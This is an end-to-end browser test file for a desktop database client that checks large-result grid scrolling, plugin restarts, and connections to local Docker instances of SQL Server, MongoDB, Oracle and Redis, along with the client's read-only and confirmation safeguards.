      await page.waitForTimeout(300);
      // The row at the top is 12345 (rows are 24 px high).
      await page.mouse.click(box.x + rowNum + idW + 20, box.y + 34 + 12, { button: "right" });
      await openSubmenu(big.locator(".result-grid-menu").getByRole("menuitem", { name: "Filter ▸" }));
      await big.getByRole("menuitem", { name: "name contains 'item 12345'" }).click();
      await big.locator(ROWS, { hasText: "11 of 1,000,000 rows" }).waitFor({ timeout: 60_000 });
    });
    await big.getByRole("button", { name: "Reset filters" }).click();
    await big.locator(ROWS, { hasText: /^1,000,000 rows/ }).waitFor({ timeout: 60_000 });
    // Every value of a column as an IN list: two for "lucky", too many for "id".
    const luckyX = box.x + rowNum + (await widths()).slice(0, 3).reduce((a, b) => a + b, 0) + 20;
    timings.inList = await longestFrameGap(async () => {
      const before = await page.evaluate(() => window.__copied.length);
      await page.mouse.click(luckyX, box.y + 18, { button: "right" });
      await big.locator(".result-grid-menu").getByRole("menuitem", { name: "Copy all values as SQL IN list" }).click();
      assert.equal(await copied(before + 1), "(TRUE, FALSE)");
    });
    await page.mouse.click(box.x + rowNum + 20, box.y + 18, { button: "right" });
    await big.locator(".result-grid-menu").getByRole("menuitem", { name: "Copy all values as SQL IN list" }).click();
    await big.locator(".grid-notice.error", { hasText: "more than 10000 different values" }).waitFor();
    await shot("12a5-grid-million");
    const report = Object.entries(timings).map(([name, t]) => `${name} ${t.elapsed} ms (longest frame gap ${t.gap} ms)`).join(", ");
    console.log(`  1M rows: ${report}`);
    writeFileSync(join(shots, "million-rows.json"), JSON.stringify(timings, null, 2));
    for (const [name, t] of Object.entries(timings)) {
      // The query itself streams a million rows in: only the rest must keep painting.
      if (name !== "load") assert.ok(t.gap < 1000, `${name}: the UI froze for ${t.gap} ms`);
    }
    await page.keyboard.press("Control+w");
  }

  // On the personal DuckDB connection "analytics" (and its sales table) the DuckDB step made.
  step("five million rows, past the browser's height cap: Ctrl+End, the scroll bar and the wheel reach every row (SDB-109)", { needs: ["DuckDB: a new database file"] });
  {
    const huge = await newQuery("analytics", "select range as id from range(5000000) limit 5000000;");
    await run(huge);
    await huge.locator(ROWS, { hasText: "5,000,000 rows" }).waitFor({ timeout: 180_000 });
    const grid = huge.locator(".grid-scroller");
    const box = await grid.boundingBox();
    const viewH = await grid.evaluate((el) => el.clientHeight);
    const rowNum = 9 * 8 + 12; // "5,000,000" in the row-number gutter
    // 5,000,000 rows of 24 px are 120,000,034 px: the spacer stays under Chromium's cap.
    const spacer = await grid.evaluate((el) => el.scrollHeight);
    assert.ok(spacer < 33_554_428, `the spacer is ${spacer} px`);
    // The row the grid announces for its selected cell, once its value is read.
    const cell = grid.getByRole("gridcell");
    const selectedRow = async () => {
      const [, row, value] = (await cell.textContent()).match(/^Row ([\d,]+), id \(.+\): (\d+)$/);
      const number = Number(row.replace(/,/g, ""));
      assert.equal(Number(value), number - 1, "the row shows its own value");
      return number;
    };
    // A click on the first and the last row the grid shows, then the row it selected. The grid
    // announces a cell only when the core has answered its value, and until then the cell keeps
    // the previous one's text, which is a row too: read right after the click it is the row
    // selected before. Each announcement is a cell with an id of its own, written whole before
    // the grid points at it, so the new row is there once the grid points at another id. A click
    // on the cell already selected announces nothing new, so each click here is on another row.
    const gridHandle = await grid.elementHandle();
    const clickRow = async (y) => {
      const before = await grid.getAttribute("aria-activedescendant");
      await page.mouse.click(box.x + rowNum + 20, y);
      await page.waitForFunction(([el, before]) => {
        const id = el.getAttribute("aria-activedescendant");
        return id !== null && id !== before && /^Row [\d,]+, id \(.+\): \d+$/.test(document.getElementById(id)?.textContent ?? "");
      }, [gridHandle, before]);
      return selectedRow();
    };
    const clickTop = () => clickRow(box.y + 34 + 12);
    const clickBottom = () => clickRow(box.y + viewH - 12);
    assert.equal(await clickTop(), 1);
    // Ctrl+End selects the last row and scrolls it into view, where a click finds it (from the
    // row above it, so that the click selects another row).
    await page.keyboard.press("Control+End");
    await cell.getByText(/^Row 5,000,000, id \(.+\): 4999999$/).waitFor();
    await page.keyboard.press("ArrowUp");
    await cell.getByText(/^Row 4,999,999, id \(.+\): 4999998$/).waitFor();
    assert.equal(await clickBottom(), 5_000_000);
    await setTheme("dark", "dark");
    await shot("12a6-grid-past-height-cap-dark");
    await setTheme("light", "light");
    await shot("12a6-grid-past-height-cap-light");
    // The wheel moves the rows by its own pixels, not by pixels of the shorter spacer (each
    // one about four rows' worth here): 240 px up is ten rows, whatever delta the page got.
    await grid.evaluate((el) => {
      window.__gridWheel = { y: 0, modes: [] };
      el.addEventListener("wheel", (e) => { window.__gridWheel.y += e.deltaY; window.__gridWheel.modes.push(e.deltaMode); });
    });
    await page.mouse.move(box.x + rowNum + 20, box.y + 200);
    // The wheel event reaches the page after `mouse.wheel` returns; the grid's own listener
    // scrolls in the same dispatch, before this one counts it.
    await page.mouse.wheel(0, -240);
    await page.waitForFunction(() => window.__gridWheel.modes.length > 0);
    const wheel = await page.evaluate(() => window.__gridWheel);
    assert.ok(wheel.y < 0 && wheel.modes.every((mode) => mode === 0), `wheel ${JSON.stringify(wheel)}`);
    // The last row ended at the bottom; the row now at the bottom is that many pixels higher.
    assert.equal(await clickBottom(), Math.floor((5_000_000 * 24 - 12 + wheel.y) / 24) + 1);
    // The scroll bar: its middle shows the middle rows, its end the last row. A click reads the
    // container's position when it lands (`contentTop`), not the scroll event that follows.
    await grid.evaluate((el) => (el.scrollTop = (el.scrollHeight - el.clientHeight) / 2));
    const middle = await clickTop();
    assert.ok(Math.abs(middle - 2_500_000) < 1_000, `the middle of the scroll shows row ${middle}`);
    await grid.evaluate((el) => (el.scrollTop = el.scrollHeight));
    assert.equal(await clickBottom(), 5_000_000);
    // Ctrl+Home goes back to the first row (then one down, so that the click selects another row).
    await page.keyboard.press("Control+Home");
    await cell.getByText(/^Row 1, id \(.+\): 0$/).waitFor();
    await page.keyboard.press("ArrowDown");
    await cell.getByText(/^Row 2, id \(.+\): 1$/).waitFor();
    assert.equal(await clickTop(), 1);
    await page.keyboard.press("Control+w");
  }
  // A second tab on the same file (DuckDB opens a file once per process: they share it).
  const second = await newQuery("analytics", "select count(*) as n from sales;");
  await run(second);
  await second.locator(ROWS, { hasText: "1 row" }).waitFor();

  // On the second DuckDB tab the step before left open.
  step("plugin processes: Settings › Plugins shows DuckDB's process, Restart loses its sessions, and a tab reconnects by hand", { needs: ["five million rows"] });
  {
    // SDB-399. The numbers are the core's, read for that one process.
    let pid = null;
    await withSettings("plugins", async (settings) => {
      const row = settings.locator('.plugin-row[data-plugin="spelaiondb-plugin-duckdb"]');
      const usage = row.locator(".plugin-process");
      await usage.waitFor();
      assert.match(await usage.innerText(), /^Running: .+ of memory, .+ processor, \d+ sessions?\.$/);
      pid = await usage.getAttribute("data-pid");
      // Read again every two seconds: the processor share needs two readings.
      await row.locator(".plugin-process", { hasText: "%" }).waitFor({ timeout: 10_000 });
      await shot("sdb-399-plugin-process");
      // No transaction is open: it restarts without asking.
      await row.getByRole("button", { name: "Restart" }).click();
      await row.getByText("Restarted: its sessions were lost.", { exact: false }).waitFor();
      assert.equal(await page.getByRole("dialog", { name: /Restart .* with an open transaction\?/ }).count(), 0);
    });
    // Its tabs say their session was lost at once (ADR-028), and nothing ran again.
    const lostTab = second.locator(".status-lost");
    await lostTab.waitFor();
    assert.match(await lostTab.innerText(), /Connection lost/);
    await lostTab.getByRole("button", { name: "Reconnect" }).click();
    await second.locator(".status-connected").waitFor();
    await second.getByText("Reconnected. Nothing was run again.", { exact: true }).waitFor();
    await replaceQuery(second, "select * from range(3);");
    await run(second);
    await second.locator(ROWS, { hasText: "3 rows" }).waitFor();
    // A new process serves it.
    await withSettings("plugins", async (settings) => {
      const usage = settings.locator('.plugin-row[data-plugin="spelaiondb-plugin-duckdb"] .plugin-process');
      await usage.waitFor();
      assert.notEqual(await usage.getAttribute("data-pid"), pid, "the plugin was started again");
    });
  }

  step("SQL Server: a new connection, a batch with two result sets");
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard");
  // Not "SQL Server LocalDB" (ADR-068): the card named exactly so.
  await wizard.locator(".engine-card").filter({ has: page.locator(".engine-card-name", { hasText: /^SQL Server$/ }) }).click();
  await wizard.getByLabel("Name", { exact: true }).fill("SQL Server (Docker)");
  await wizard.getByLabel("Host", { exact: true }).fill("127.0.0.1");
  await wizard.getByLabel("Port", { exact: true }).fill("11433");
  await wizard.getByLabel("User", { exact: true }).fill("sa");
  // Asked every time: never stored, not even in the keychain.
  await wizard.getByRole("checkbox", { name: "Save password" }).uncheck();
  await wizard.getByLabel("Password", { exact: true }).fill("Spelaion-test-1");
  await wizard.getByRole("tab", { name: "Options" }).click();
  await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: /Connected · 16\./ }).waitFor();
  await wizard.getByRole("button", { name: "Save", exact: true }).click();
  await wizard.waitFor({ state: "detached" });
  assert.match(readFileSync(join(userDir, "connections", "sql-server-docker.toml"), "utf8"), /engine = "sqlserver"/);
  panel = await newQuery("SQL Server (Docker)", "select name from sys.databases where name = 'master'\nselect 1 as a, N'ñandú' as b");
  await run(panel);
  await page.getByRole("dialog").getByText("Password for SQL Server (Docker)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("Spelaion-test-1");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  // One batch, two result sets: two result tabs.
  await panel.locator(".result-tabs button", { hasText: /^Result 2/ }).waitFor();
  // The tab's database, from sys.databases; switching runs the next statements there.
  const sqlServerDatabase = panel.getByLabel("Database", { exact: true });
  await sqlServerDatabase.locator('option[value="tempdb"]').waitFor({ state: "attached" });
  await page.waitForFunction((el) => !el.disabled && el.value === "master", await sqlServerDatabase.elementHandle());
  await sqlServerDatabase.selectOption("tempdb");
  await page.waitForFunction((el) => !el.disabled && el.value === "tempdb", await sqlServerDatabase.elementHandle());
  // A grid read in one database is read-only once the tab picks another, and nothing is
  // written there: tempdb and spelaion hold the same table and key.
  await replaceQuery(panel, [
    "if db_id('spelaion') is null create database spelaion",
    "go",
    "if object_id('spelaion.dbo.sdb137') is null create table spelaion.dbo.sdb137 (id int primary key, name varchar(20))",
    "go",
    "delete from spelaion.dbo.sdb137 where id = 1",
    "go",
    "insert into spelaion.dbo.sdb137 values (1, 'spelaion')",
    "go",
    "if object_id('tempdb.dbo.sdb137') is null create table tempdb.dbo.sdb137 (id int primary key, name varchar(20))",
    "go",
    "delete from tempdb.dbo.sdb137 where id = 1",
    "go",
    "insert into tempdb.dbo.sdb137 values (1, 'tempdb')",
  ].join("\n"));
  await run(panel);
  await panel.getByText("Statement 7:", { exact: false }).waitFor();
  await page.locator(".tabbar .tab.active .tab-running").waitFor({ state: "detached" });
  await replaceQuery(panel, "select id, name from sdb137");
  await run(panel);
  await panel.getByRole("button", { name: "Add row" }).and(panel.locator(":enabled")).waitFor();
  await sqlServerDatabase.selectOption("spelaion");
  await page.waitForFunction((el) => !el.disabled && el.value === "spelaion", await sqlServerDatabase.elementHandle());
  await panel.locator(".result-read-only", { hasText: "Read-only: the rows were read on another connection or database: run the query again" }).waitFor();
  assert.equal(await panel.getByRole("button", { name: "Add row" }).count(), 0, "no row edit bar on rows read in another database");
  {
    const box = await panel.locator(".grid-scroller").boundingBox();
    await page.mouse.dblclick(box.x + 52 + 110 + 20, box.y + 34 + 12);
    await twoFrames();
    assert.equal(await panel.locator("input.cell-editor").count(), 0, "a cell read in tempdb cannot be edited in spelaion");
    await page.keyboard.type("x");
    assert.equal(await panel.locator("input.cell-editor").count(), 0, "typing cannot edit a read-only result");
  }
  await shot("12a4-database-changed-read-only-light");
  await darkShot("12a4-database-changed-read-only-dark");
  // Nothing was written in either database: two rows only if both still hold their names.
  await replaceQuery(panel, "select n from (values (1), (2)) v(n) where (select name from spelaion.dbo.sdb137 where id = 1) = 'spelaion' and (select name from tempdb.dbo.sdb137 where id = 1) = 'tempdb'");
  await run(panel);
  await panel.locator(ROWS, { hasText: "2 rows" }).waitFor();
  await sqlServerDatabase.selectOption("tempdb");
  await page.waitForFunction((el) => !el.disabled && el.value === "tempdb", await sqlServerDatabase.elementHandle());
  // PRINT and low-severity RAISERROR reach the Messages tab (ADR-035).
  await replaceQuery(panel, "print 'hello from the smoke test'\nraiserror('a low severity message', 10, 1)");
  await run(panel);
  await panel.getByText("INFO: hello from the smoke test").waitFor();
  await panel.getByText("INFO: a low severity message").waitFor();
  await shot("12a4-sqlserver");
  // Needs (e2e/steps.mjs): on the SQL Server connection the step before added.
  step("a Run pressed right after connecting to SQL Server waits for the connection and its database list, then runs (SDB-525)", { needs: ["SQL Server: a new connection, a batch with two result sets"] });
  {
    // A new query connects at once; its password is asked every time.
    await page.locator('.connection-row:has-text("SQL Server (Docker)") > .label').dblclick();
    const fresh = page.locator(".tab-panel:not([hidden])");
    await page.getByRole("dialog").getByText("Password for SQL Server (Docker)").waitFor();
    await page.getByLabel("Password", { exact: true }).fill("Spelaion-test-1");
    // Whether the tab said it waits: the notice may be gone before the result arrives.
    await page.evaluate(() => {
      window.__runWaited = false;
      const seen = () => { if (document.querySelector(".tab-panel:not([hidden])")?.textContent.includes("Waiting to run:")) window.__runWaited = true; };
      window.__runWaitObserver = new MutationObserver(seen);
      window.__runWaitObserver.observe(document.body, { subtree: true, childList: true, characterData: true });
    });
    await page.getByRole("button", { name: "Connect", exact: true }).click();
    // Typed and run at once, while the tab connects or lists its databases: never dropped.
    await fresh.locator(".cm-content").click();
    await page.keyboard.insertText("select 'pressed while connecting' as w");
    await page.keyboard.press("Control+Enter");
    await fresh.locator(ROWS, { hasText: "1 row" }).waitFor();
    // Nothing waits any more.
    assert.equal(await fresh.getByText(/^Waiting to run:/).count(), 0);
    const waited = await page.evaluate(() => { window.__runWaitObserver.disconnect(); return window.__runWaited; });
    console.log(`  the run ${waited ? "waited, as the tab said" : "found the tab ready"}`);
    await page.keyboard.press("Control+w");
    await panel.locator(".cm-content").waitFor();
  }
  // Needs (e2e/steps.mjs): on the SQL Server session the step before connected.
  step("process monitor: SQL Server sessions and supported actions", { needs: ["a Run pressed right after connecting to SQL Server waits for the connection and its database list, then runs (SDB-525)"] });
  await activities.getByRole("button", { name: "Processes", exact: true }).click();
  await page.locator("#processes-sidebar").getByRole("button", { name: "SQL Server (Docker)", exact: true }).click();
  const sqlServerMonitor = page.getByRole("region", { name: "Processes", exact: true });
  await sqlServerMonitor.locator(".process-table tbody tr:has(.process-own)").waitFor();
  await sqlServerMonitor.locator(".process-table tbody tr:not(:has(.process-own))").first().click();
  assert.ok(await sqlServerMonitor.getByRole("button", { name: "Cancel query" }).isDisabled());
  assert.equal(await sqlServerMonitor.getByRole("button", { name: "Cancel query" }).getAttribute("title"), "SQL Server can only end another session, not cancel its query separately.");
  assert.ok(await sqlServerMonitor.getByRole("button", { name: "End connection" }).isEnabled());
  await activities.getByRole("button", { name: "Connections", exact: true }).click();

  // Needs (e2e/steps.mjs): on the SQL Server connection the SQL Server step added.
  step("explorer: a SQL Server connection's databases, each in a session of its own (ADR-094, SDB-554)", { needs: ["SQL Server: a new connection, a batch with two result sets"] });
  {
    // Two databases of the server, each with a row that says which one it is.
    const sqlcmd = (sql) => execFileSync("docker", [
      "compose", "-f", join(root, "testing/docker/compose.yaml"), "exec", "-T", "sqlserver",
      "/opt/mssql-tools18/bin/sqlcmd", "-C", "-S", "localhost", "-U", "sa", "-P", "Spelaion-test-1",
      "-b", "-h", "-1", "-W", "-Q", `SET NOCOUNT ON; ${sql}`,
    ], { encoding: "utf8" }).trim();
    for (const database of ["smoke_mssql_hr", "smoke_mssql_sales"]) {
      sqlcmd(`IF DB_ID(N'${database}') IS NULL CREATE DATABASE [${database}]`);
      sqlcmd(`USE [${database}]; IF OBJECT_ID(N'dbo.smoke_marker') IS NULL CREATE TABLE dbo.smoke_marker (name nvarchar(128)); DELETE FROM dbo.smoke_marker; INSERT INTO dbo.smoke_marker VALUES (N'${database}')`);
    }
    // Landing in master, as an RDS login does, and naming the two others in the form.
    await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
    const wizard = page.locator(".modal.wizard");
    await wizard.locator(".engine-card").filter({ has: page.locator(".engine-card-name", { hasText: /^SQL Server$/ }) }).click();
    await wizard.getByLabel("Name", { exact: true }).fill("SQL Server databases");
    await wizard.getByLabel("Host", { exact: true }).fill("127.0.0.1");
    await wizard.getByLabel("Port", { exact: true }).fill("11433");
    await wizard.getByLabel("Database", { exact: true }).fill("master");
    await wizard.getByLabel("User", { exact: true }).fill("sa");
    await wizard.getByRole("checkbox", { name: "Save password" }).uncheck();
    const choices = wizard.getByRole("radiogroup", { name: "Databases" });
    // Its own only keeps the picker's USE, and says so (ADR-094 point 2).
    await choices.getByRole("radio", { name: "Only master (a tab can still change database with USE)" }).waitFor();
    await choices.getByRole("radio", { name: "These databases too" }).check();
    await wizard.locator('textarea[name="databases"]').fill("smoke_mssql_sales\nSMOKE_MSSQL_HR");
    await shot("sdb-554-sqlserver-form");
    await wizard.getByRole("tab", { name: "Options" }).click();
    await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
    await wizard.getByRole("button", { name: "Save", exact: true }).click();
    await wizard.waitFor({ state: "detached" });
    assert.match(readFileSync(join(userDir, "connections", "sql-server-databases.toml"), "utf8"), /databases = \[\s*"smoke_mssql_sales",\s*"SMOKE_MSSQL_HR",?\s*\]/);

    const node = page.locator('.node:has(> .connection-row:has-text("SQL Server databases"))');
    await node.locator(".connection-row .twisty").click();
    await page.getByRole("dialog").getByText("Password for SQL Server databases").waitFor();
    await page.getByLabel("Password", { exact: true }).fill("Spelaion-test-1");
    await page.getByRole("button", { name: "Connect", exact: true }).click();
    // Its own database first, then the two it names (matched without regard to case), in the
    // server's order; no other database of the server.
    const databaseRow = (name) => node.locator(".database-row").filter({ has: page.locator(".label", { hasText: new RegExp(`^${name}$`) }) });
    await databaseRow("master \\(its own\\)").waitFor();
    await databaseRow("smoke_mssql_hr").waitFor();
    await databaseRow("smoke_mssql_sales").waitFor();
    assert.equal(await node.locator(".database-row").count(), 3);
    assert.equal(await databaseRow("tempdb").count(), 0, "a database the file does not name is not listed");
    // Logins are the server's: under the connection, not under a database.
    await node.locator(".folder-row .label", { hasText: /^Logins$/ }).first().waitFor();
    assert.equal(await node.locator(".database-node .folder-row .label", { hasText: /^Logins$/ }).count(), 0);

    // Expanding another database opens exactly one more session, logged into it.
    const sessionsOn = (database) => Number(sqlcmd(`SELECT count(*) FROM sys.dm_exec_sessions WHERE is_user_process = 1 AND database_id = DB_ID(N'${database}')`));
    const before = sessionsOn("smoke_mssql_sales");
    const sales = databaseRow("smoke_mssql_sales");
    const salesNode = node.locator(".database-node").filter({
      has: page.locator(".database-row").filter({ has: page.locator(".label", { hasText: /^smoke_mssql_sales$/ }) }),
    });
    await sales.locator(".twisty").click();
    await salesNode.locator(".row .label", { hasText: /^dbo$/ }).first().waitFor();
    assert.equal(sessionsOn("smoke_mssql_sales"), before + 1, "one session for the expanded database");
    // Its users and roles belong to it: under its row.
    await salesNode.locator(".row .label", { hasText: /^Users$/ }).first().waitFor();
    await shot("sdb-554-sqlserver-databases");
    await setTheme("dark", "dark");
    await shot("sdb-554-sqlserver-databases-dark");
    await setTheme("light", "light");

    // A query opened from its row is on that database, with the session picker, never USE's.
    await sales.click({ button: "right" });
    await page.getByRole("menu", { name: "Database smoke_mssql_sales" }).getByRole("menuitem", { name: "New query", exact: true }).click();
    const salesPanel = page.locator(".tab-panel:not([hidden])");
    const ran = async (rows) => {
      await salesPanel.locator(ROWS, { hasText: new RegExp(`(^|[^0-9])${rows} rows?\\b`) }).waitFor();
      await page.locator(".tabbar .tab.active .tab-running").waitFor({ state: "detached" });
    };
    await salesPanel.locator(".status-connected").waitFor();
    const picker = salesPanel.locator('select[name="tab-database"]');
    await picker.waitFor();
    assert.equal(await salesPanel.locator('select[aria-label="Database"]:not([name="tab-database"])').count(), 0, "no USE picker on such a connection");
    assert.equal(await picker.inputValue(), "smoke_mssql_sales");
    await salesPanel.locator(".cm-content").click();
    await page.keyboard.insertText("select name from dbo.smoke_marker where name = db_name();");
    await run(salesPanel);
    await ran(1);
    await shot("sdb-554-sqlserver-picker");

    // The picker shows `database` and can be used again. The tab drops it while it connects and
    // shows a new one after, so each check queries it again (an element held from before the
    // switch is detached and never changes); the page's default timeout bounds the wait.
    const pickerShows = (database) => page.waitForFunction((expected) => {
      const select = document.querySelector('.tab-panel:not([hidden]) select[name="tab-database"]');
      return select !== null && select.value === expected && !select.disabled;
    }, database);
    // Choosing another is a disconnect and a connect: to master, then to hr. A switch the user
    // chose is not a lost connection.
    await picker.selectOption("master");
    await pickerShows("master");
    await salesPanel.locator(".status-connected").waitFor();
    assert.equal(await salesPanel.locator(".status-lost").count(), 0, "a database switch is not a lost connection");
    await replaceQuery(salesPanel, "select name from sys.databases where db_name() = N'master' and name in (N'master', N'tempdb');");
    await run(salesPanel);
    await ran(2);
    await picker.selectOption("smoke_mssql_hr");
    await pickerShows("smoke_mssql_hr");
    await salesPanel.locator(".status-connected").waitFor();
    assert.equal(await salesPanel.locator(".status-lost").count(), 0, "a database switch is not a lost connection");
    await replaceQuery(salesPanel, "select name from dbo.smoke_marker cross join (values (1), (2), (3)) as n(i) where name = db_name();");
    await run(salesPanel);
    await ran(3);
    // A USE typed by the user still runs; the picker shows where the session is.
    await replaceQuery(salesPanel, "USE [smoke_mssql_sales];");
    await run(salesPanel);
    await page.locator(".tabbar .tab.active .tab-running").waitFor({ state: "detached" });
    await pickerShows("smoke_mssql_sales");
    await page.locator(".tabbar .tab.active .close").click();

    // Disconnecting from its row closes its session; deleting the connection closes the rest.
    await sales.click({ button: "right" });
    await page.getByRole("menu", { name: "Database smoke_mssql_sales" }).getByRole("menuitem", { name: "Disconnect", exact: true }).click();
    await salesNode.locator(".row .label", { hasText: /^dbo$/ }).first().waitFor({ state: "detached" });
    await (await connectionMenu("SQL Server databases")).getByRole("menuitem", { name: "Delete…" }).click();
    const deleteDatabases = page.getByRole("dialog", { name: "Delete connection?" });
    await deleteDatabases.getByRole("button", { name: "Delete connection", exact: true }).click();
    await deleteDatabases.waitFor({ state: "detached" });
    await page.locator(".connection-row", { hasText: "SQL Server databases" }).waitFor({ state: "detached" });
  }

  step("MongoDB: a new connection, shell statements sent as commands, a collection opened from the explorer");
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard");
  await wizard.locator(".engine-card", { hasText: "MongoDB" }).click();
  await wizard.getByLabel("Name", { exact: true }).fill("MongoDB (Docker)");
  await wizard.getByLabel("Host", { exact: true }).fill("127.0.0.1");
  await wizard.getByLabel("Port", { exact: true }).fill("27017");
  await wizard.getByLabel("User", { exact: true }).fill("spelaion");
  await wizard.getByRole("checkbox", { name: "Save password" }).uncheck();
  await wizard.getByLabel("Password", { exact: true }).fill("spelaion");
  await wizard.getByLabel("Database", { exact: true }).fill("spelaion_smoke");
  // No session setup, read-only mode or agents (ADR-056): the form says why instead.
  assert.equal(await wizard.getByRole("tab", { name: "Session" }).count(), 0);
  await wizard.getByRole("tab", { name: "Options" }).click();
  await wizard.getByText(/^Read-only mode and agents are not available for this engine yet/).waitFor();
  await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: /Connected · 8\./ }).waitFor();
  await shot("12a5-mongodb-form");
  await wizard.getByRole("button", { name: "Save", exact: true }).click();
  await wizard.waitFor({ state: "detached" });
  {
    const file = readFileSync(join(userDir, "connections", "mongodb-docker.toml"), "utf8");
    assert.match(file, /engine = "mongodb"/);
    assert.doesNotMatch(file, /read_only|\[session\]/);
  }
  // The core reads each line and sends its command document; the text is never run.
  panel = await newQuery("MongoDB (Docker)", 'db.smoke.replaceOne({_id: 1}, {name: "ñandú", n: NumberLong(1)}, {upsert: true})\ndb.smoke.find({_id: 1})');
  await run(panel);
  await page.getByRole("dialog").getByText("Password for MongoDB (Docker)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  await panel.locator(".grid-scroller").waitFor();
  // What the core cannot read is refused where it is, and nothing is sent.
  await replaceQuery(panel, "db.smoke.find({$where: function () { return true }})");
  await run(panel);
  await panel.getByText(/the shell's JavaScript is not run/).first().waitFor();
  // The guard asks from the command, not the text.
  await replaceQuery(panel, "db.smoke.drop()");
  await run(panel);
  risk = page.getByRole("dialog", { name: "Run these statements?" });
  assert.equal(await risk.locator(".risk-list pre").innerText(), "db.smoke.drop()");
  await page.keyboard.press("Enter");
  await risk.waitFor({ state: "detached" });
  // No SQL completion is loaded for a language that is not SQL, so nothing fails there.
  assert.equal(await panel.getByText(/^Could not load completion metadata/).count(), 0);
  // The explorer lists the database's collections; opening one runs a bounded find.
  await page.locator('.connection-row:has-text("MongoDB (Docker)") .twisty').click();
  // The password was not saved: the explorer's own session asks for it too.
  await page.getByRole("dialog").getByText("Password for MongoDB (Docker)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  const mongoSchema = page.getByRole("button", { name: "Expand or collapse schema spelaion_smoke", exact: true });
  if ((await mongoSchema.getAttribute("aria-expanded")) !== "true") await mongoSchema.click();
  const collections = mongoSchema.locator("xpath=..").getByRole("button", { name: "Expand or collapse Collections", exact: true });
  if ((await collections.getAttribute("aria-expanded")) !== "true") await collections.click();
  const tabsBeforeCollection = await page.getByRole("tab").count();
  await mongoSchema.locator("xpath=..").locator(".leaf-row", { hasText: /^smoke/ }).dblclick();
  await page.waitForFunction((count) => document.querySelectorAll('[role="tab"]').length > count, tabsBeforeCollection);
  const collectionPanel = page.locator(".tab-panel:not([hidden])");
  await collectionPanel.locator(".cm-content", { hasText: 'db.getSiblingDB("spelaion_smoke").getCollection("smoke").find({}).limit(200)' }).waitFor();
  await collectionPanel.locator(ROWS, { hasText: "1 row" }).waitFor();
  await shot("12a5-mongodb");

  step("Oracle: the safety note says what the DBA sets, and the connection test checks the read barrier (ADR-092, SDB-477)");
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard");
  await wizard.locator(".engine-card").filter({ has: page.locator(".engine-card-name", { hasText: /^Oracle$/ }) }).click();
  await wizard.getByLabel("Name", { exact: true }).fill("Oracle read-only (Docker)");
  await wizard.getByLabel("Host", { exact: true }).fill("127.0.0.1");
  await wizard.getByLabel("Port", { exact: true }).fill("11521");
  await wizard.getByLabel("Service name", { exact: true }).fill("FREEPDB1");
  // First the writable user: the barrier's step fails, after the login, and names why.
  await wizard.getByLabel("User", { exact: true }).fill("spelaion");
  await wizard.getByRole("checkbox", { name: "Save password" }).uncheck();
  await wizard.getByLabel("Password", { exact: true }).fill("spelaion");
  await wizard.getByRole("tab", { name: "Options" }).click();
  await wizard.getByText(/^Read-only mode and agents rest on this database, not on SpelaionDB/).waitFor();
  await wizard.getByRole("checkbox", { name: "Read-only", exact: true }).check();
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: /Failed at step \d+: User not read-only/ }).waitFor({ timeout: 60_000 });
  const oracleLog = wizard.locator(".test-log");
  await oracleLog.locator(".step.failed", { hasText: "Check that the database keeps this user read-only" }).waitFor();
  await oracleLog.locator(".step.failed", { hasText: "ALTER USER <user> READ ONLY" }).waitFor();
  await shot("12a5b-oracle-barrier-writable");
  // Then the read-only user of testing/docker: every step passes, the barrier's too.
  await wizard.getByRole("tab", { name: "Main" }).click();
  await wizard.getByLabel("User", { exact: true }).fill("spelaion_ro");
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: /Connected/ }).waitFor({ timeout: 60_000 });
  await oracleLog.locator(".step.ok", { hasText: "Check that the database keeps this user read-only" }).waitFor();
  await wizard.getByRole("button", { name: "Cancel", exact: true }).click();
  await wizard.waitFor({ state: "detached" });

  step("Redis: a new connection, command lines sent as arguments, a key opened from the explorer");
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  wizard = page.locator(".modal.wizard");
  await wizard.locator(".engine-card", { hasText: "Redis" }).filter({ hasNotText: "Valkey" }).click();
  await wizard.getByLabel("Name", { exact: true }).fill("Redis (Docker)");
  await wizard.getByLabel("Host", { exact: true }).fill("127.0.0.1");
  await wizard.getByLabel("Port", { exact: true }).fill("16379");
  // Redis's default user: a password and no user name.
  await wizard.getByRole("checkbox", { name: "Save password" }).uncheck();
  await wizard.getByLabel("Password", { exact: true }).fill("spelaion");
  assert.equal(await wizard.getByRole("tab", { name: "Session" }).count(), 0);
  await wizard.getByRole("tab", { name: "Options" }).click();
  await wizard.getByText(/^Read-only mode and agents are not available for this engine yet/).waitFor();
  await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
  await wizard.getByRole("button", { name: "Test connection" }).click();
  await wizard.locator(".test-result", { hasText: /Connected · 7\./ }).waitFor();
  await wizard.getByRole("button", { name: "Save", exact: true }).click();
  await wizard.waitFor({ state: "detached" });
  assert.match(readFileSync(join(userDir, "connections", "redis-docker.toml"), "utf8"), /engine = "redis"/);
  panel = await newQuery("Redis (Docker)", 'SET spelaion:smoke "ñandú"\nGET spelaion:smoke');
  await run(panel);
  await page.getByRole("dialog").getByText("Password for Redis (Docker)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  assert.equal(await panel.getByText(/^Could not load completion metadata/).count(), 0);
